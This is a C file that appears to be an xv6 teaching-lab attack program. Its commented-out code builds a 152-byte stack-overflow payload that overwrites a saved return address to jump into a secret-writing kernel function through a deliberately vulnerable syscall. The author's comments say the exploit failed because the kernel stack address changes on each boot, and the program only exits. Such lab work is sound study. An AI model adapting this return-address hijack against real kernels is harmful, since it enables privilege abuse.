#include "kernel/types.h"
#include "user/user.h"
#include "kernel/stat.h"

/*
栈布局 copyin dest = sp+16
sp+144 offset 128 from dest: saved s0
sp+152 offset 136 from dest: saved ra
payload total len = 152
*/
#define OFFSET_S0 128
#define OFFSET_RA 136
#define PAYLOAD_SIZE 152

int main(void)
{
/* 每次 QEMU 启动，sys_vuln 入口的内核 sp 都会改变，
    fake_s0`必须 GDB 断点现场获取，无法硬编码写死到 attack.c。
    而QEMU 重启后 exp 直接缺页崩溃，判断在本机环境内无法实现 attack。

    uint8 *buf = malloc(PAYLOAD_SIZE);
    memset(buf, 0x44, PAYLOAD_SIZE);
    char write_data[64] = "MySecret123456";
    int i;
    for(i = 0; i < sizeof(write_data) && write_data[i] != '\0'; i++){
        buf[i] = write_data[i];
    }

    uint64 fake_s0 = 0x0;
    *(uint64 *)(buf + OFFSET_S0) = fake_s0;
    // jump to sys_secret_write+22: 0x80001ffe
    uint64 fake_ra = 0x80001ffe;
    *(uint64 *)(buf + OFFSET_RA) = fake_ra;

    printf("payload size %d\n", PAYLOAD_SIZE);
    printf("fake_s0: %#lx fake_ra: %#lx\n", fake_s0, fake_ra);
    syscall(SYS_VULN, buf, PAYLOAD_SIZE);

    free(buf);
*/
    exit(1);
}
